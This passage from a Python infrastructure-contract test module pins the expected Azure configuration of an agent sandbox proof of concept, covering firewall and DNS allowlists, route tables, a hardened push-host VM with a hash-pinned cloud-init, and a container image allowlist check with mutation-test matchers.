# endpoint. Placeholders as in EXPECTED_NSG_RULES, plus "<firewall-ip>" (main's firewallPrivateIp).
GATEWAY_RT = "rt-fap-aca-infra"
SANDBOX_RT = "rt-fap-aca-sandbox"
BUILD_RT = "rt-fap-build"
SUBNET_ROUTE_TABLES = {ACA_SUBNET_NAME: GATEWAY_RT, SANDBOX_SUBNET_NAME: SANDBOX_RT, BUILD_SUBNET_NAME: BUILD_RT}
EXPECTED_ROUTES = {
    GATEWAY_RT: {"default-to-firewall": ("0.0.0.0/0", "VirtualAppliance", "<firewall-ip>"),
                 "registry-endpoint-direct": ("<registry-ip>/32", "VnetLocal", None),
                 "registry-data-endpoint-direct": ("<data-ip>/32", "VnetLocal", None)},
    SANDBOX_RT: {"default-to-firewall": ("0.0.0.0/0", "VirtualAppliance", "<firewall-ip>"),
                 "registry-endpoint-direct": ("<sandbox-registry-ip>/32", "VnetLocal", None),
                 "registry-data-endpoint-direct": ("<sandbox-data-ip>/32", "VnetLocal", None)},
    # WI#27: the push host keeps all four endpoints direct (it pushes to both registries).
    BUILD_RT: {"default-to-firewall": ("0.0.0.0/0", "VirtualAppliance", "<firewall-ip>"),
               "registry-endpoint-direct": ("<registry-ip>/32", "VnetLocal", None),
               "registry-data-endpoint-direct": ("<data-ip>/32", "VnetLocal", None),
               "sandbox-registry-endpoint-direct": ("<sandbox-registry-ip>/32", "VnetLocal", None),
               "sandbox-registry-data-endpoint-direct": ("<sandbox-data-ip>/32", "VnetLocal", None)},
}
# The firewall's private IP: main's one derivation (cidrHost index 3 of AzureFirewallSubnet, the
# first address Azure hands out there), passed unchanged to the routes and to the firewall module,
# whose `privateIp` output fails the deployment if the firewall came up on another address.
EXPECTED_FIREWALL_PRIVATE_IP_VAR = "[cidrHost(parameters('firewallSubnetPrefix'), 3)]"
EXPECTED_FIREWALL_PRIVATE_IP = "10.40.3.4"
EXPECTED_FIREWALL_IP_GUARD = (
    "[if(equals(reference('firewall').ipConfigurations[0].properties.privateIPAddress, parameters('expectedPrivateIp')), "
    "reference('firewall').ipConfigurations[0].properties.privateIPAddress, fail(format('firewall private IP {0} is not "
    "the routes'' next hop {1}', reference('firewall').ipConfigurations[0].properties.privateIPAddress, "
    "parameters('expectedPrivateIp'))))]")

# WI#16 firewall: Basic, one policy, application rules only. Per rule collection group:
#   group -> (priority, {collection -> (priority, action, {rule -> (sources, protocols, target FQDNs)})}).
# "<infra>"/"<sandbox>" are the ACA subnet prefixes, "<build>" snet-build's (WI#27). The deny-all
# group is the lowest priority.
FIREWALL_NAME = "afw-fap-agent-poc"
FIREWALL_POLICY = "afwp-fap-agent-poc"
FIREWALL_MODULE_TYPES = sorted(["Microsoft.Network/azureFirewalls", "Microsoft.Network/firewallPolicies",
                                "Microsoft.Network/firewallPolicies/ruleCollectionGroups",
                                "Microsoft.Network/firewallPolicies/ruleCollectionGroups",
                                "Microsoft.Network/firewallPolicies/ruleCollectionGroups",
                                "Microsoft.Network/publicIPAddresses", "Microsoft.Network/publicIPAddresses",
                                "Microsoft.Insights/diagnosticSettings"])
# login.microsoftonline.com is written as environment().authentication.loginEndpoint's host (the
# linter forbids the literal); the contract resolves that one pinned expression to it.
ENTRA_LOGIN_HOST_EXPR = "[replace(replace(environment().authentication.loginEndpoint, 'https://', ''), '/', '')]"
ENTRA_LOGIN_HOST = "login.microsoftonline.com"
PLATFORM_FQDNS = ("mcr.microsoft.com", "*.data.mcr.microsoft.com", "packages.aks.azure.com", "acs-mirror.azureedge.net")
ENTRA_FQDNS = ("login.microsoft.com", ENTRA_LOGIN_HOST, f"*.{ENTRA_LOGIN_HOST}", "*.login.microsoft.com",
               "*.identity.azure.net")
# WI#27: what the push host builds from, from snet-build only: MCR (base images; its layer blobs
# come from the Microsoft-only data.mcr.microsoft.com subtree, the platform collections' reviewed
# wildcard), Azure Linux's package repository, and the Python package index's file host (wheels
# installed by direct URL and hash with --no-index; fix round 1, S-M3: pypi.org is out). No
# Docker Hub, no pypi.org, no upload.pypi.org.
BUILD_FQDNS = ("mcr.microsoft.com", "*.data.mcr.microsoft.com", "packages.microsoft.com", "files.pythonhosted.org")
EXPECTED_FIREWALL_RULES = {
    "rcg-platform": (200, {
        "sandbox-platform": (100, "Allow", {"sandbox-aca-platform": (("<sandbox>",), (("Https", 443),), PLATFORM_FQDNS)}),
        "gateway-platform": (110, "Allow", {"gateway-aca-platform": (("<infra>",), (("Https", 443),),
                                                                     PLATFORM_FQDNS + ENTRA_FQDNS)}),
    }),
    "rcg-build": (300, {
        "build-host": (100, "Allow", {"build-images-and-packages": (("<build>",), (("Https", 443),), BUILD_FQDNS)}),
    }),
    "rcg-deny-all": (65000, {
        "deny-all": (65000, "Deny", {"deny-all": (("*",), (("Http", 80), ("Https", 443)), ("*",))}),
    }),
}
EXPECTED_FIREWALL_POLICY_PROPERTIES = {"sku": {"tier": "Basic"}, "threatIntelMode": "Alert"}
EXPECTED_PUBLIC_IP = ({"name": "Standard", "tier": "Regional"}, {"publicIPAllocationMethod": "Static",
                                                                  "publicIPAddressVersion": "IPv4"})
# Zones anyone can create names in (or point names from). No firewall wildcard may sit over one,
# and no DNS allowlist entry may be one or a parent of one (the WI#19 record's parent rule). The
# DNS policy's one stated exception is privatelink.azurecr.io (DNS_STATED_EXCEPTIONS): the
# VNet-linked private zone of that name answers for its whole subtree.
CUSTOMER_NAMEABLE_ZONES = ("azurecr.io", "privatelink.azurecr.io", "data.azurecr.io", "azureedge.net", "azurefd.net",
                           "trafficmanager.net", "cloudapp.azure.com", "azurewebsites.net", "core.windows.net",
                           "azmk8s.io", "azurecontainerapps.io", "vault.azure.net", "servicebus.windows.net",
                           "applicationinsights.azure.com", "opinsights.azure.com", "monitor.azure.com",
                           "edgekey.net", "akamaiedge.net", "cloudfront.net", "fastly.net")
DNS_STATED_EXCEPTIONS = frozenset({"privatelink.azurecr.io"})

# WI#16 DNS resolver policy. Rules: name -> (priority, action, domain list). `.` is Block at the
# lowest priority from the first deploy and never Alert; no rule may be Alert or disabled.
DNS_POLICY = "dnspol-fap-agent-poc"
DNS_POLICY_MODULE_TYPES = sorted(["Microsoft.Network/dnsResolverPolicies", "Microsoft.Network/dnsResolverDomainLists",
                                  "Microsoft.Network/dnsResolverDomainLists",
                                  "Microsoft.Network/dnsResolverPolicies/dnsSecurityRules",
                                  "Microsoft.Network/dnsResolverPolicies/dnsSecurityRules",
                                  "Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks",
                                  "Microsoft.Insights/diagnosticSettings"])
EXPECTED_DNS_RULES = {"allow-platform": (100, "Allow", "dnsdl-fap-allow"),
                      "allow-gateway": (110, "Allow", "dnsdl-fap-gateway"),
                      "block-all": (65000, "Block", "dnsdl-fap-block-all")}
# The allowlist, exactly ("<gateway-registry>"/"<sandbox-registry>": the registries' names main
# passes, "<location>": the PoC region). Not in it yet, by design: the exact hcp and CNAME-target
# names the probe job's observation shows, each reviewed before it is added.
EXPECTED_DNS_ALLOWLIST = ("mcr.microsoft.com.", "packages.aks.azure.com.", "acs-mirror.azureedge.net.",
                          f"{ENTRA_LOGIN_HOST}.", "login.microsoft.com.", "identity.azure.net.",
                          "<gateway-registry>.azurecr.io.", "<gateway-registry>.<location>.data.azurecr.io.",
                          "<sandbox-registry>.azurecr.io.", "<sandbox-registry>.<location>.data.azurecr.io.",
                          "privatelink.azurecr.io.",
                          # WI#27: the push host's build sources (mcr.microsoft.com. is listed above;
                          # pypi.org. is not, fix round 1 S-M3).
                          "packages.microsoft.com.", "files.pythonhosted.org.")
DNS_BLOCK_ALL = (".",)

# WI#16 flow log: on the sandbox subnet, in the subscription's existing Network Watcher (the one
# deployment outside the PoC resource group), writing to the PoC's own storage account.
FLOW_LOG_NAME = "fl-fap-aca-sandbox"
FLOW_LOG_RETENTION_DAYS = 30
EXPECTED_FLOW_LOG_PROPERTIES = {"targetResourceId": "[parameters('targetSubnetId')]",
                                "storageId": "[parameters('storageAccountId')]", "enabled": True,
                                "format": {"type": "JSON", "version": 2},
                                "retentionPolicy": {"days": "[parameters('retentionDays')]", "enabled": True}}
# The flow-log storage account: no shared key (Network Watcher falls back to a token), a network
# ACL that denies everything except Azure's trusted services (the access path Network Watcher
# documents), TLS 1.2, HTTPS only, no anonymous blob access, no cross-tenant replication.
EXPECTED_STORAGE = ("StorageV2", {"name": "Standard_LRS"}, {
    "accessTier": "Hot", "allowSharedKeyAccess": False, "defaultToOAuthAuthentication": True,
    "publicNetworkAccess": "Enabled",
    "networkAcls": {"defaultAction": "Deny", "bypass": "AzureServices", "ipRules": [], "virtualNetworkRules": []},
    "minimumTlsVersion": "TLS1_2", "supportsHttpsTrafficOnly": True, "allowBlobPublicAccess": False,
    "allowCrossTenantReplication": False, "allowedCopyScope": "AAD", "isLocalUserEnabled": False,
    "isSftpEnabled": False})

# WI#16 probe job: the only job definition, in the sandbox environment, no identity, the image
# pinned by digest (the linux/amd64 manifest of mcr.microsoft.com/azurelinux/base/core:3.0, read
# from MCR on 2026-10-15 with `docker buildx imagetools inspect` and checked against the registry
# API's Docker-Content-Digest and the manifest body's sha256).
PROBE_JOB = "job-fap-egress-probe"
PROBE_IMAGE = ("mcr.microsoft.com/azurelinux/base/core@"
               "sha256:d739e9f630a2e7d5ec02f88b8c5e567b8f44282a98dcb28072be33d859dbaa31")
EXPECTED_PROBE_JOB_PROPERTIES = {
    "environmentId": "[parameters('environmentId')]", "workloadProfileName": "Consumption",
    "configuration": {"triggerType": "Manual", "replicaTimeout": 600, "replicaRetryLimit": 0,
                      "manualTriggerConfig": {"parallelism": 1, "replicaCompletionCount": 1}},
    "template": {"containers": [{"name": "probe", "image": PROBE_IMAGE, "command": ["sleep"], "args": ["120"],
                                 "resources": {"cpu": "[json('0.25')]", "memory": "0.5Gi"}}]}}

# WI#27 push host: the one VM, in snet-build, with exactly these compiled properties. No public
# IP (its one NIC has one private IP configuration), password login off (the SSH public key is a
# deploy-time parameter without a default, Azure's required Linux credential, unusable without an
# inbound path), Trusted Launch with Secure Boot and vTPM, encryption at host, the OS image pinned
# by version (Azure Linux 3 Gen2, read with `az vm image show` on 2026-10-17), the push identity
# alone attached. Size Standard_D2als_v6, not the B1s/B2s the story priced: those are restricted
# for this subscription in the region (`az vm list-skus`: NotAvailableForSubscription, read
# 2026-10-18), and the newer B-series families (Basv2, Bsv2) have a zero core quota on it (what-if
# preflight QuotaExceeded, 2026-10-17).
PUSH_HOST_VM = "vm-fap-push"
PUSH_HOST_ADMIN = "fappush"
PUSH_HOST_SIZE = "Standard_D2als_v6"
PUSH_HOST_IMAGE = {"publisher": "MicrosoftCBLMariner", "offer": "azure-linux-3", "sku": "azure-linux-3-gen2",
                   "version": "3.20260923.01"}
# A pinned marketplace image version is numeric dot-separated (never `latest`).
PINNED_IMAGE_VERSION = re.compile(r"\d+(?:\.\d+)+")
PUSH_HOST_SECURITY = {"securityType": "TrustedLaunch", "uefiSettings": {"secureBootEnabled": True, "vTpmEnabled": True},
                      "encryptionAtHost": True}
EXPECTED_PUSH_HOST_IDENTITY = {"type": "UserAssigned", "userAssignedIdentities": {
    "[format('{0}', resourceId('Microsoft.ManagedIdentity/userAssignedIdentities', parameters('identityName')))]": {}}}
PUSH_HOST_SSH_KEYS = [{"path": "[format('/home/{0}/.ssh/authorized_keys', parameters('adminUsername'))]",
                       "keyData": "[parameters('sshPublicKey')]"}]
# Fix round 1 (S-M1): the push host's first-boot cloud-init, passed as customData (Bicep inlines the
# file as base64 in a template variable). Pinned by the sha256 of its exact bytes; any edit is a
# reviewed re-pin. Checked ahead of the hash, for clear messages: the cloud-config header (without
# it cloud-init ignores the file), the DOCKER-USER drops for the instance metadata service and the
# wireserver (TCP 80 and 32526; DNS on 53 stays open), the docker.service drop-in that applies them
# after every daemon start, Docker managing iptables, and BuildKit's network-host and
# security-insecure entitlements off. Host networking for builds is forbidden outright, and no
# credential-shaped value may appear (customData is readable by anyone who can read the VM).
# Fix round 2: the buildx plugin is installed (without it `docker build` falls back to the legacy
# builder, which ignores the entitlements: security N2); daemon.json is staged and written into
# place only after the packages are installed (reviewer N3), and the runcmd steps run fail-fast
# in this order (PUSH_HOST_CLOUD_INIT_RUNCMD_ORDER); the package update runs before Docker starts
# and so before the runbook's gate (security N4); the rules script refuses a missing DOCKER-USER
# chain instead of creating one nothing jumps to (reviewer N4).
PUSH_HOST_CLOUD_INIT_SHA256 = "e600e88142b41a19caa8c7db9ea9864e3660979d05fe29525629307add924133"
PUSH_HOST_CLOUD_INIT_HEADER = "#cloud-config\n"
PUSH_HOST_CLOUD_INIT_REQUIRED = (
    "add -d 169.254.169.254/32 -j DROP",
    "add -d 168.63.129.16/32 -p tcp --dport 80 -j DROP",
    "add -d 168.63.129.16/32 -p tcp --dport 32526 -j DROP",
    "ExecStartPost=/usr/local/sbin/fap-docker-user-rules",
    '"iptables": true',
    '"network-host": false',
    '"security-insecure": false',
    "iptables -S DOCKER-USER >/dev/null",
    "moby-buildx",
)
PUSH_HOST_CLOUD_INIT_FORBIDDEN = ("--network host", "--network=host", '"network-host": true', "iptables -N DOCKER-USER",
                                  "- path: /etc/docker/daemon.json")
# The runcmd lines, which must all appear, in this order (each after the previous one).
PUSH_HOST_CLOUD_INIT_RUNCMD_ORDER = (
    "  - set -eu\n",
    "  - [tdnf, -y, update]\n",
    "  - [tdnf, -y, install, moby-engine, moby-cli, moby-buildx, jq]\n",
    '  - [install, -D, -m, "0644", /usr/local/share/fap-push/daemon.json, /etc/docker/daemon.json]\n',
    "  - [systemctl, daemon-reload]\n",
    "  - [systemctl, enable, docker.service]\n",
    "  - [systemctl, restart, docker.service]\n",
)
# What the exact property comparison sees in place of the customData value once it has been verified.
PUSH_HOST_CLOUD_INIT = f"<cloud-init sha256:{PUSH_HOST_CLOUD_INIT_SHA256}>"
EXPECTED_PUSH_HOST_VM_PROPERTIES = {
    "hardwareProfile": {"vmSize": PUSH_HOST_SIZE},
    "storageProfile": {"diskControllerType": "NVMe", "imageReference": PUSH_HOST_IMAGE,
                       "osDisk": {"createOption": "FromImage", "caching": "ReadWrite", "deleteOption": "Delete",
                                  "managedDisk": {"storageAccountType": "StandardSSD_LRS"}}},
    "osProfile": {"computerName": "[parameters('name')]", "adminUsername": "[parameters('adminUsername')]",
                  "linuxConfiguration": {"disablePasswordAuthentication": True, "provisionVMAgent": True,
                                         "ssh": {"publicKeys": PUSH_HOST_SSH_KEYS}},
                  "allowExtensionOperations": True, "customData": PUSH_HOST_CLOUD_INIT},
    "securityProfile": PUSH_HOST_SECURITY,
    "networkProfile": {"networkInterfaces": [
        {"id": "[resourceId('Microsoft.Network/networkInterfaces', format('nic-{0}', parameters('name')))]",
         "properties": {"deleteOption": "Delete"}}]},
}
EXPECTED_PUSH_HOST_NIC_PROPERTIES = {"ipConfigurations": [
    {"name": "ipconfig", "properties": {"subnet": {"id": "[parameters('subnetId')]"}, "privateIPAllocationMethod": "Dynamic"}}]}

# WI#27 / R-IMAGE-ALLOWLIST (#28): every container image the deployed tree references must be a
# `<registry>/<path>@sha256:<digest>` that catalogue/images.json lists as a registry entry. The
# allowlist is parsed and matched by the runtime's own code (poc/sandbox/images.py), so the tree
# and admission share one notion of "allowlisted". Read from the file every time (never the
# module's monkeypatchable path).
IMAGE_ALLOWLIST_FILE = ROOT / "catalogue" / "images.json"
# Keys that hold a container image reference (ACA containers and init containers), case-folded.
IMAGE_KEYS = frozenset({"image"})
# Fix round 1 (S-L1, R5) and fix round 2 (security N1, reviewer N6) scanned ACA resources for
# image-shaped strings and chased the expressions around them function by function. Round 3's
# review bypassed that six ways (a `$fxv#` file variable, a module output, a user-defined
# `__bicep.variables()`, a dotless-i key, `InitContainers` cased differently, a registry-less tag
# passed by main), after bypasses in rounds 1 and 2. Operator decision 2026-10-21: change the
# design, not the regexes.
#
# Fix round 3: in every resource whose type case-folds to `microsoft.app/`, the contract is an
# ALLOWLIST BY CONSTRUCTION over the whole compiled resource (every key, `properties` included):
#   1. Keys: every object key is ASCII, is not an ARM expression, is an identifier (ACA_KEY;
#      AB#36, S-LOW-1: `image `, `image\0` or `\timage` is ASCII but is not `image` to this check,
#      whatever a reader that trims or stops at a NUL makes of it), and no object holds two keys
#      that are equal after case-folding (ARM matches property names case-insensitively).
#   2. Expressions: every ARM expression string (`[`, not the `[[` escape) sits at a path pinned
#      in ACA_EXPRESSION_ALLOWLIST, keyed by the case-folded type and the case-folded JSON path
#      with array items wildcarded (`[*]`). Anything else fails with its path. The allowlist is
#      exactly what the tree uses today (test_aca_expression_allowlist_is_exactly_what_the_tree_uses)
#      and holds no position at or above a container list, a container, `template` or
#      `properties`, so none of those can ever be an expression (round 1's literal-JSON rule, kept
#      as a pin in that test). Its paths are leaves of the resource's structure, but not all
#      scalars (AB#36, R-LOW-3): `tags` resolves to an object, which is followed and checked like
#      any followed value (rules 1, 4 and 5).
#   3. Following: an allowed expression may call only parameters(), variables() and json() of a
#      number (namespaced functions such as `__bicep.variables` are not plain: _ARM_FUNCTION_CALL
#      reads dotted names). Each variables()/parameters() call must name a literal identifier
#      (`$fxv#0`, a computed name or any other shape fails closed) and is followed: a variable into
#      the template (its expressions under the same rules, evaluated by _arm_eval), a parameter
#      into the value the deployment passes, which is a literal, an expression _arm_eval resolves
#      in the passing template, or, only where the allowlist entry names a resource type, a module
#      output (`reference('<module>').outputs.<o>.value`) whose declared value is one resourceId()
#      call of exactly that type, so it is a resource id string and can carry no object or list.
#      Anything else fails closed. A followed value carries no expression of its own and passes
#      rules 1, 4 and 5 like the resource does.
#   4. Images: every value under a key that case-folds to `image`, after resolution, is a literal
#      `<registry>/<path>@sha256:<digest>` on catalogue/images.json, whatever its shape
#      (`alpine:3` fails like a tag does).
#   5. Kept from rounds 1-2: every literal string shaped like a registry reference, under any
#      key, and every string naming an `@sha256:` digest, is an image reference too. Registry
#      hosts match case-insensitively; only an ARM resource type name (capital M, as ARM writes
#      it) of a provider namespace the tree pins is not image-shaped.
# The resolved what-if payloads get rules 1, 4 and 5, and no expression at all (an unresolved
# `reference()` in a Microsoft.App payload fails). Other image-bearing types (Container Instances,
# sessionPools' customContainerTemplate, deploymentScripts, Web/sites linuxFxVersion) are kept
# out by the resource inventory; adding one needs an image-path rule here first. AB#36 (S-LOW-5,
# fix round 2 S3): IMAGE_REVIEWED_TYPES is an allowlist for that, so widening the inventory alone
# is not enough.
IMAGE_SHAPED = re.compile(r"(?<![\w./-])(?:[a-z0-9-]+\.)+[a-z]{2,}(?::\d+)?/[a-z0-9._/-]+", re.I)
_ARM_STRING_LITERAL = re.compile(r"'((?:[^']|'')*)'")
ACA_EXPRESSION_FUNCTIONS = frozenset({"parameters", "variables", "json"})
# Rule 1 (AB#36, S-LOW-1): the shape every key in a Microsoft.App resource (and in a value an
# expression there resolves to) must have. Every key in today's tree has it.
ACA_KEY = re.compile(r"[A-Za-z_][A-Za-z0-9_]*")
# AB#36 (S-LOW-5; fix round 2, S3: an allowlist, not a list of known image-bearing types, which can
# never be complete): the resource types _check_image_allowlist has been reviewed for, case-folded
# and matched exactly. Every other type fails the check, whatever the resource inventory admits,
# because a type can run or carry a container image somewhere no rule here reads (App Service's
# `DOCKER|<ref>`, a Spring app's customContainer, a VM run command, an ACR build task, ...).
# Microsoft.App/jobs and managedEnvironments are read by rules 1-5; every other type here carries
# no container image in a field the check does not scan (`image` keys and `@sha256:` strings).
# The VM is reviewed through its whole property set, pinned exactly by _check_push_host (the
# cloud-init customData byte for byte, and no userData, applicationProfile or any other property
# beyond the pinned ones), which _check_image_allowlist runs (fix round 3, S11); VM extensions and
# run commands are separate types and are not on this list.
# Exactly the types today's tree declares (test_image_reviewed_types_are_exactly_what_the_tree_declares).
# Admitting a type means reviewing where it can carry an image, writing that rule into the check
# and adding the type here, in the same reviewed change.
IMAGE_REVIEWED_TYPES = frozenset(t.casefold() for t in (
    "Microsoft.App/jobs", "Microsoft.App/managedEnvironments",
    "Microsoft.Authorization/roleAssignments", "Microsoft.Compute/virtualMachines",
    "Microsoft.ContainerRegistry/registries", "Microsoft.Insights/diagnosticSettings",
    "Microsoft.Insights/scheduledQueryRules", "Microsoft.ManagedIdentity/userAssignedIdentities",
    "Microsoft.Network/azureFirewalls", "Microsoft.Network/dnsResolverDomainLists",
    "Microsoft.Network/dnsResolverPolicies", "Microsoft.Network/dnsResolverPolicies/dnsSecurityRules",
    "Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks", "Microsoft.Network/firewallPolicies",
    "Microsoft.Network/firewallPolicies/ruleCollectionGroups", "Microsoft.Network/networkInterfaces",
    "Microsoft.Network/networkSecurityGroups", "Microsoft.Network/networkWatchers",
    "Microsoft.Network/networkWatchers/flowLogs", "Microsoft.Network/privateDnsZones",
    "Microsoft.Network/privateDnsZones/A", "Microsoft.Network/privateDnsZones/virtualNetworkLinks",
    "Microsoft.Network/privateEndpoints", "Microsoft.Network/privateEndpoints/privateDnsZoneGroups",
    "Microsoft.Network/publicIPAddresses", "Microsoft.Network/routeTables", "Microsoft.Network/virtualNetworks",
    "Microsoft.OperationalInsights/workspaces", "Microsoft.Resources/deployments",
    "Microsoft.Resources/resourceGroups", "Microsoft.Storage/storageAccounts",
))
# Dotted names on purpose (fix round 3, M5): a user-defined Bicep function compiles to
# `__bicep.<name>()`, which must not read as the plain `<name>()`.
_ARM_FUNCTION_CALL = re.compile(r"([A-Za-z_][\w.]*)\s*\(")
_ARM_JSON_NUMBER = re.compile(r"json\('-?\d+(?:\.\d+)?'\)", re.I)
# A followable reference: variables('<identifier>') or parameters('<identifier>'), not preceded by
# a name character or a dot (so `__bicep.variables(...)` is not one).
_ARM_NAMED_REFERENCE = re.compile(r"(?<![\w.])(variables|parameters)\('([A-Za-z_]\w*)'\)", re.I)
_ARM_MODULE_OUTPUT = re.compile(r"\[reference\('([A-Za-z_]\w*)'\)\.outputs\.([A-Za-z_]\w*)\.value\]")
# `Microsoft.<Provider>/<type>[/<child>...][@<api-version>]`, letters only, with the capital M that
# ARM and Bicep write. Case-sensitive on purpose: the round-1 (lower-case) pattern could never match
# a capitalised `Microsoft.`, so the exemption excuses nothing that pattern flagged.
_ARM_TYPE_NAME = re.compile(r"(Microsoft\.[A-Za-z]+)(?:/[A-Za-z]+)+(?:@\d{4}-\d{2}-\d{2}(?:-preview)?)?")
ARM_PROVIDER_NAMESPACES = frozenset(t.split("/")[0].lower() for t in EXPECTED_API_VERSIONS)
# Fix round 3: the only places an ARM expression may sit in a Microsoft.App resource, per type, as
# {path: None, or the resource type a module output passed there must be a resourceId() of}. WI#13
# (task jobs, the gateway app) and any new ACA resource add their expression paths here on purpose;
# an image path admits only an expression that resolves to a literal (rules 3 and 4 above).
ACA_EXPRESSION_ALLOWLIST = {
    "Microsoft.App/managedEnvironments": {
        "name": None,
        "location": None,
        "tags": None,
        "properties.vnetConfiguration.infrastructureSubnetId": "Microsoft.Network/virtualNetworks/subnets",
        "properties.infrastructureResourceGroup": None,
    },
    "Microsoft.App/jobs": {
        "name": None,
        "location": None,
        "tags": None,
        "properties.environmentId": "Microsoft.App/managedEnvironments",
        "properties.template.containers[*].image": None,
        "properties.template.containers[*].resources.cpu": None,
    },
}
# An array item in a path (keys are tuple elements of their own, so no key spelling collides with it).
_ITEM = None


def _aca_path(spec: str) -> tuple:
    """`a.b[*].c` -> ('a', 'b', _ITEM, 'c'), case-folded."""
    path: list = []
    for part in spec.split("."):
        items = 0
        while part.endswith("[*]"):
            part, items = part[:-3], items + 1
        path += [part.casefold()] + [_ITEM] * items
    return tuple(path)


def _aca_path_text(path: tuple) -> str:
    """('a', 'b', _ITEM, 'c') -> `a.b[*].c`."""
    return "".join("[*]" if k is _ITEM else (f".{k}" if i else k) for i, k in enumerate(path))


ACA_EXPRESSION_PATHS = {(rtype.casefold(), _aca_path(p)): output for rtype, paths in ACA_EXPRESSION_ALLOWLIST.items()
                        for p, output in paths.items()}


def _aca_expression_path_allowed(rtype: str, path: tuple) -> bool:
    """The real matcher: exact (case-folded type, case-folded wildcarded path) membership."""
    return (rtype.casefold(), path) in ACA_EXPRESSION_PATHS


def _aca_expression_path_prefix_match(rtype: str, path: tuple) -> bool:
    """DELIBERATELY WRONG matcher, for the mutation test only (fix round 3): admits any path whose
    containing object holds an allowlisted path (a prefix match). It shows that the exact matcher
    is load-bearing: wi27-r3-expression-at-a-non-allowlisted-path slips through this one."""
    return any(t == rtype.casefold() and p[:len(path) - 1] == path[:-1] for t, p in ACA_EXPRESSION_PATHS)


def _aca_expression_path_any_type_match(rtype: str, path: tuple) -> bool:
    """DELIBERATELY WRONG matcher, for the mutation test only (AB#36, S-LOW-2): admits a path the
    allowlist holds for any Microsoft.App type. ab36-expression-at-a-path-of-the-other-aca-type
    slips through it."""
    return any(p == path for _, p in ACA_EXPRESSION_PATHS)


def _aca_expression_path_item_blind_match(rtype: str, path: tuple) -> bool:
    """DELIBERATELY WRONG matcher, for the mutation test only (AB#36, R-LOW-1): compares paths with
    their array items dropped, so `a[*].b` and `a.b[*]` are one path to it.
    ab36-expression-in-a-list-at-an-allowlisted-path slips through it."""
    def blind(p: tuple) -> tuple:
        return tuple(k for k in p if k is not _ITEM)
    return any(t == rtype.casefold() and blind(p) == blind(path) for t, p in ACA_EXPRESSION_PATHS)


# The workspaces, by the names main passes: the gateway environment's, and (WI#16) two capped
# ones task code can reach: the bypass evidence (firewall and DNS logs) and the sandbox
# environment's console/system logs, kept apart so stdout cannot exhaust the evidence's cap.
# Each carries the documented daily-cap alert.
GATEWAY_WORKSPACE = "log-fap-agent-poc"
EGRESS_WORKSPACE = "log-fap-sandbox-egress"
SANDBOX_WORKSPACE = "log-fap-sandbox-console"
WORKSPACES = (GATEWAY_WORKSPACE, EGRESS_WORKSPACE, SANDBOX_WORKSPACE)
CAP_ALERT_QUERY = '_LogOperation | where Category =~ "Ingestion" | where Detail contains "OverQuota"'
EXPECTED_CAP_ALERT_PROPERTIES = {
    "displayName": "[format('Daily cap reached: {0}', parameters('name'))]",
    "description": "The workspace hit its daily ingestion cap; logs are dropped for the rest of the day.",
    "severity": 2, "enabled": True,
    "scopes": ["[resourceId('Microsoft.OperationalInsights/workspaces', parameters('name'))]"],
    "evaluationFrequency": "PT5M", "windowSize": "PT5M",
    "criteria": {"allOf": [{"query": CAP_ALERT_QUERY, "timeAggregation": "Count", "operator": "GreaterThan",
                            "threshold": 0, "failingPeriods": {"numberOfEvaluationPeriods": 1,
                                                               "minFailingPeriodsToAlert": 1}}]},
    "autoMitigate": False}

# The two ACA environments, by the names main passes: the subnet each is injected into (by
# name) and the platform-managed infrastructure resource group main names for it. The gateway
# environment will host the gateway app (WI#13); at most one app with ingress may exist, and
# only there (MAX_GATEWAY_INGRESS_APPS; WI#13 tightens it to exactly one). The sandbox
# environment hosts only the sandbox jobs (WI#13) and no app with ingress.
GATEWAY_ENV = "cae-fap-agent-poc"
SANDBOX_ENV = "cae-fap-sandbox"
ENVIRONMENTS = {
    GATEWAY_ENV: (ACA_SUBNET_NAME, "[format('{0}-aca-infra', variables('resourceGroupName'))]", "-aca-infra"),
    SANDBOX_ENV: (SANDBOX_SUBNET_NAME, "[format('{0}-aca-sandbox-infra', variables('resourceGroupName'))]",
                  "-aca-sandbox-infra"),
}
# At most one app with ingress, in the gateway environment (WI#13 adds it: the gateway). Until
# the static-IP second pass, the sandbox-to-gateway rules target the whole gateway subnet, so a
# second app with ingress there would be reachable from task code.
MAX_GATEWAY_INGRESS_APPS = 1

# The registries: Premium (private link needs it) and exactly these properties. No public
# network access and no trusted-service bypass, so each one's only path is its private
# endpoint; no admin user (password); no dedicated data endpoints (the private endpoint already
# serves the regional data endpoint); no zone redundancy (cost). Anonymous pull is explicitly
# off on the gateway registry and on on the sandbox registry, and nowhere else.
EXPECTED_REGISTRY_SKU = {"name": "Premium"}
# The export policy is disabled, so no export pipeline can copy artifacts out of a registry.
EXPECTED_EXPORT_POLICY = {"exportPolicy": {"status": "disabled"}}
EXPECTED_REGISTRY_PROPERTIES = {"adminUserEnabled": False, "anonymousPullEnabled": False, "dataEndpointEnabled": False,
                                "publicNetworkAccess": "Disabled", "networkRuleBypassOptions": "None",
                                "zoneRedundancy": "Disabled", "policies": EXPECTED_EXPORT_POLICY}
EXPECTED_SANDBOX_REGISTRY_PROPERTIES = {**EXPECTED_REGISTRY_PROPERTIES, "anonymousPullEnabled": True}
# The private endpoints' four static IPs: main variables derived from the private-endpoint
# prefix in one place (so they lie inside it), passed unchanged to the network module (NSG
# rules) and the registry module (ipConfigurations). cidrHost is 0-based over a prefix's usable
# hosts (index 0 = .1); Azure reserves .0-.3, so indexes 3/4 are .4/.5 and 5/6 are .6/.7.
# EXPECTED_ENDPOINT_IPS are their values at main's default prefix (the what-if resolves and compares them).
EXPECTED_ENDPOINT_IP_VARS = {"registryEndpointIp": "[cidrHost(parameters('privateEndpointSubnetPrefix'), 3)]",
                             "registryDataEndpointIp": "[cidrHost(parameters('privateEndpointSubnetPrefix'), 4)]",
                             "sandboxRegistryEndpointIp": "[cidrHost(parameters('privateEndpointSubnetPrefix'), 5)]",
                             "sandboxRegistryDataEndpointIp": "[cidrHost(parameters('privateEndpointSubnetPrefix'), 6)]"}
EXPECTED_ENDPOINT_IPS = {"registryEndpointIp": "10.40.1.4", "registryDataEndpointIp": "10.40.1.5",
                         "sandboxRegistryEndpointIp": "10.40.1.6", "sandboxRegistryDataEndpointIp": "10.40.1.7"}
# The two registries, by role: the acr.bicep parameter holding the registry's name, the name
# main passes for it, its pinned properties, and its endpoint's two IP variables (login server,
# data endpoint). The gateway registry alone carries AcrPull.
REGISTRIES = {
    "gateway": ("name", "[format('acrfapagentpoc{0}', variables('suffix'))]", EXPECTED_REGISTRY_PROPERTIES,
